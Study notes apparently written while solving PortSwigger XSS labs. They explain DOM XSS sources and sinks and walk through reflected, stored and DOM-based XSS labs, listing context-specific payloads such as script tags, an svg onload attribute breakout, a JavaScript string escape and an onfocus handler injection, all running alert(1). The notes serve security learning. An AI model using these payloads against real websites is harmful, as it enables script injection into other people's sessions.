# PortSwigger XSS Labs

## What is a Source?

A **Source** is the place where JavaScript gets data from.

Think of it as the **input**.

Example:

```javascript
location.search
```

If the URL is:

```text
https://example.com/?name=Krishna
```

Then,

```javascript
location.search
```

returns

```text
?name=Krishna
```

Since the user controls the URL, **the user controls this data.**

**Example Sources**

- `location.search`
- `location.hash`
- `document.cookie`
- `document.URL`
- `window.name`
- `localStorage`

---

## What is a Sink?

A **Sink** is the place where data is used.

Think of it as the **destination**.

Example:

```javascript
document.write(location.search);
```

Here,

- `location.search` supplies the data.
- `document.write()` writes that data into the webpage.

**Example Sinks**

- `document.write()`
- `innerHTML`
- `outerHTML`
- `insertAdjacentHTML()`
- `eval()`
- `setTimeout()` (string)
- `setInterval()` (string)

---

# Data Flow

```text
Attacker Input
      │
      ▼
Source (location.search)
      │
      ▼
No Sanitization
      │
      ▼
Sink (document.write)
      │
      ▼
DOM XSS
```

---

# Example

```javascript
document.write(location.search);
```

URL

```text
https://example.com/?Hello
```

Output

```text
?Hello
```

---

# Dangerous Example

```javascript
document.write(location.search);
```

URL

```text
https://example.com/?<script>alert(1)</script>
```

Output

```html
<script>alert(1)</script>
```

The browser executes the JavaScript, resulting in a DOM-Based XSS vulnerability.

---

# Easy Way to Remember

## Source

Where data **comes from**.

## Sink

Where data **goes** or **is executed**.

```text
Source
   │
   ▼
User Input
   │
   ▼
Sink
   │
   ▼
Browser executes the code
```

---

# One-Line Definition

A DOM XSS vulnerability occurs when **attacker-controlled data flows from a Source into a dangerous Sink without proper sanitization.**

---

# PortSwigger XSS Labs

## 1. Lab: Reflected XSS into HTML Context (Nothing Encoded)

### Objective

Inject JavaScript through the search parameter.

### Payload

```html
<script>alert(1)</script>
```

### Steps

1. Open the lab.
2. Paste the payload into the search box.
3. Click **Search**.
4. The application reflects your input into the page without encoding it.
5. The browser executes the script.

### XSS Type

- Reflected XSS

### Source

- Search parameter

### Sink

- HTML page

---

## 2. Lab: Stored XSS into HTML Context (Nothing Encoded)

### Objective

Store malicious JavaScript inside a blog comment.

### Payload

```html
<script>alert(1)</script>
```

### Steps

1. Open the blog.
2. Enter the payload into the comment box.
3. Fill in Name, Email and Website.
4. Click **Post Comment**.
5. Return to the blog page.
6. The stored comment is rendered.
7. The browser executes the script.

### XSS Type

- Stored XSS

### Source

- Comment field

### Sink

- Blog comment section

---

## 3. Lab: DOM XSS in `document.write()` Sink Using `location.search` Source

### Objective

Exploit a DOM XSS caused by:

```javascript
document.write(location.search)
```

### Understanding the Vulnerability

Suppose the page contains:

```html
<img src="/resources/images/search.png?search=USER_INPUT">
```

Internally, JavaScript builds it like:

```javascript
document.write(
'<img src="/resources/images/search.png?search='
+ location.search +
'">'
);
```

Your input becomes part of the **`src` attribute**.

### Step 1

Search for any random string.

Example

```text
hello123
```

### Step 2

Open Developer Tools (**F12**) and inspect the page.

You'll see your input inside the `img src` attribute.

Example

```html
<img src="/resources/images/search.png?search=hello123">
```

This confirms your input reaches the sink.

---

## Why Doesn't `<script>` Work?

If you search for

```html
<script>alert(1)</script>
```

it becomes

```html
<img src="/resources/images/search.png?search=<script>alert(1)</script>">
```

The browser treats it as part of the **attribute value**, not as HTML.

So the script **does not execute**.

---

## Breaking Out of the Attribute

Close the attribute first.

Payload

```html
"><svg onload=alert(1)>
```

Result

```html
<img src="/resources/images/search.png?search=">
<svg onload=alert(1)>
```

Now:

- `"` closes the `src` attribute.
- `>` closes the `<img>` tag.
- A new `<svg>` element is created.
- `onload` executes JavaScript automatically.

The browser executes:

```javascript
alert(1)
```

### XSS Type

- DOM XSS

### Source

- `location.search`

### Sink

- `document.write()`

---

# Methodology for DOM XSS Labs

## Step 1

Identify where your input comes from.

Possible sources:

- URL parameters
- URL fragment (`#`)
- Cookies
- localStorage
- postMessage

---

## Step 2

Inspect the page.

Use:

- F12
- Elements
- View Source
- Burp Suite (optional)

Find where your input appears.

---

## Step 3

Identify the context.

Ask:

- Inside HTML?
- Inside an attribute?
- Inside JavaScript?
- Inside CSS?

The payload depends on the context.

---

## Step 4

Escape the current context.

Examples

### HTML

```html
<script>alert(1)</script>
```

### Attribute

```html
"><svg onload=alert(1)>
```

### JavaScript String

```javascript
';alert(1);//
```

### Event Handler

```html
" autofocus onfocus=alert(1) x="
```

---

## Step 5

Test execution.

Start with:

```javascript
alert(1)
```

If blocked, try another context-specific payload.

---

# Quick Revision

| XSS Type | Source | Sink | Payload |
|----------|--------|------|---------|
| Reflected | Search parameter | HTML | `<script>alert(1)</script>` |
| Stored | Comment field | HTML | `<script>alert(1)</script>` |
| DOM | `location.search` | `document.write()` | `"><svg onload=alert(1)>` |

---

# Key Formula

```text
User Input
     │
     ▼
Source
     │
     ▼
No Validation
     │
     ▼
Dangerous Sink
     │
     ▼
JavaScript Executes
     │
     ▼
XSS
```
